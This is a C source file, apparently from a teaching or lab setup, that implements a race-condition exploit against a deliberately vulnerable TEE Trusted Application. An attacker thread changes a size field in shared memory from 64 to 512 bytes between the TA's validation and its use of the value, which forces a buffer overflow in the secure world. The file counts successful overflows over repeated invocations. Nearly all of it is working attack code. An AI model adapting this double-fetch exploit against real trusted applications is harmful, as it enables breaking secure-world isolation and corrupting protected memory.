//Race condition exploit implementation
#include <stdio.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>
#include <stdlib.h>
#include <tee_client_api.h>
#include <attack_ta.h>
#include "race_attack.h"

#define SAFE_SIZE 64 // original safe size
#define ATTACK_SIZE 512 // size to overflow buffer

typedef struct {
	uint32_t *size_ptr;
	volatile int running;
} race_context_t;

// Thread that modifies shared memory during the race window
void *race_thread(void *arg)
{
	race_context_t *ctx = (race_context_t *)arg;

	while (ctx->running) {//ensure that first configuration is set
		// Wait for a new attempt to start (value becomes SAFE_SIZE)
		while (ctx->running && *ctx->size_ptr != SAFE_SIZE) {
			usleep(10);  // Check every 10us
		}

		if (!ctx->running) break;

		// Give TA time to read the initial value (64) and start validation
		usleep(500);  // Wait 500μs before attacking

		// Now change it during the TEE_Wait() window in the TA
		if (ctx->running && *ctx->size_ptr == SAFE_SIZE) {
			*ctx->size_ptr = ATTACK_SIZE;  //This will correspond to the attack
			usleep(1000);  // Keep it at 512 for 1ms to ensure it is used
		}
	}

	return NULL;
}

void run_race_condition_attack(TEEC_Context *ctx, TEEC_Session *sess)
{
	TEEC_Result res;
	TEEC_Operation op;//package sent to the TA
	TEEC_SharedMemory shm_size, shm_data, shm_output;
	
	//memory region that both Normal World and Secure World can access
	//Normal World allocates it
    //Secure World receives a pointer to it

	uint32_t err_origin;
	pthread_t attacker_thread;
	race_context_t race_ctx;

	printf("\n=== RACE CONDITION ATTACK ===\n\n");
	printf("This demonstrates a shared memopry race condition vulnerability\n");
	printf("shared memory is modified between validation and use.\n\n");

	// Allocate shared memory for size parameter
	shm_size.size = sizeof(uint32_t); // 4 bytes
	shm_size.flags = TEEC_MEM_INPUT | TEEC_MEM_OUTPUT; //Both directions
	shm_size.buffer = NULL;

	res = TEEC_AllocateSharedMemory(ctx, &shm_size);
	if (res != TEEC_SUCCESS) {
		printf("Failed to allocate shared memory for size: 0x%x\n", res);
		return;
	}

	// Allocate shared memory for data
	shm_data.size = ATTACK_SIZE; // 512 bytes
	shm_data.flags = TEEC_MEM_INPUT;//send data from CA to TA
	shm_data.buffer = NULL;

	res = TEEC_AllocateSharedMemory(ctx, &shm_data);
	if (res != TEEC_SUCCESS) {
		printf("Failed to allocate shared memory for data: 0x%x\n", res);
		TEEC_ReleaseSharedMemory(&shm_size);
		return;
	}

	// Allocate shared memory for output
	shm_output.size = ATTACK_SIZE; // 512 bytes
	shm_output.flags = TEEC_MEM_OUTPUT;//receive data from TA to CA
	shm_output.buffer = NULL;

	res = TEEC_AllocateSharedMemory(ctx, &shm_output);
	if (res != TEEC_SUCCESS) {
		printf("Failed to allocate shared memory for output: 0x%x\n", res);
		TEEC_ReleaseSharedMemory(&shm_size);
		TEEC_ReleaseSharedMemory(&shm_data);
		return;
	}

	// Fill data buffer with test pattern
	memset(shm_data.buffer, 0xAB, ATTACK_SIZE);

	// Set initial safe size
	*(uint32_t *)shm_size.buffer = SAFE_SIZE;
	race_ctx.size_ptr = (uint32_t *)shm_size.buffer;
	race_ctx.running = 1;

	// Start the attacker thread
	pthread_create(&attacker_thread, NULL, race_thread, &race_ctx);

	printf("Starting attack: Racing to modify size from %d to %d\n",
		SAFE_SIZE, ATTACK_SIZE);
	printf("Expected behavior: TA should only copy %d bytes\n", SAFE_SIZE);
	printf("Exploited behavior: TA copies %d bytes (buffer overflow)\n\n", ATTACK_SIZE);

	// Invoke the vulnerable command multiple times
	int successful_exploits = 0;
	for (int i = 0; i < 10; i++) {
		// Reset to safe size before each attempt
		*race_ctx.size_ptr = SAFE_SIZE;

		// Invoke immediately to let TA read initial value
		// The race thread will change it during TEE_Wait()

		// Prepare operation
		memset(&op, 0, sizeof(op));//Clear any leftover data from previous use
		op.paramTypes = TEEC_PARAM_TYPES(
			TEEC_MEMREF_WHOLE,
			TEEC_MEMREF_WHOLE,
			TEEC_MEMREF_WHOLE,
			TEEC_NONE
		);
		//Using TEEC_MEMREF_WHOLE inst of TEEC_MEMREF_TEMP_INPUT/ TEEC_MEMREF_TEMP_OUTPUT (Temporary buffers)
		// to be able to race the condition on shared memory

		// Set parameters using the shared memory
		op.params[0].memref.parent = &shm_size; // Which shared memory to use
		op.params[0].memref.offset = 0; // Start position in that memory
		op.params[0].memref.size = shm_size.size; // How many bytes to use

		op.params[1].memref.parent = &shm_data;
		op.params[1].memref.offset = 0;
		op.params[1].memref.size = shm_data.size;

		op.params[2].memref.parent = &shm_output;
		op.params[2].memref.offset = 0;
		op.params[2].memref.size = shm_output.size;

		// Invoke, the race thread will try to change size
		res = TEEC_InvokeCommand(sess, TA_ATTACK_CMD_VULNERABLE_COPY,
			&op, &err_origin);

		if (res == TEEC_SUCCESS) {
			uint32_t final_size = *(uint32_t *)shm_size.buffer;
			uint32_t copied = op.params[2].memref.size;

			printf("Attempt %d: SUCCESS - Size in shared mem: %u, Copied: %u bytes",
				i+1, final_size, copied);

			if (copied > SAFE_SIZE) {
				printf(" [EXPLOIT SUCCESSFUL]");
				successful_exploits++;
			}
			printf("\n");
		} else {
			printf("Attempt %d: FAILED with error 0x%x\n", i+1, res);
		}
	}

	// Stop the attacker thread
	race_ctx.running = 0;
	pthread_join(attacker_thread, NULL);

	printf("\n=== Attack Results ===\n");
	printf("Total attempts: 10\n");
	printf("Successful exploits: %d\n", successful_exploits);
	printf("Success rate: %d%%\n", successful_exploits * 10);

	if (successful_exploits > 0) {
		printf("\nVulnerability confirmed: The TA read shared memory multiple times,\n");
		printf("allowing us to change the size between validation and use.\n");
	} else {
		printf("\nNo exploits succeeded. Try increasing TEE_Wait() in the TA.\n");
	}

	// Cleanup
	TEEC_ReleaseSharedMemory(&shm_size);
	TEEC_ReleaseSharedMemory(&shm_data);
	TEEC_ReleaseSharedMemory(&shm_output);

	printf("\nAttack complete\n");
}
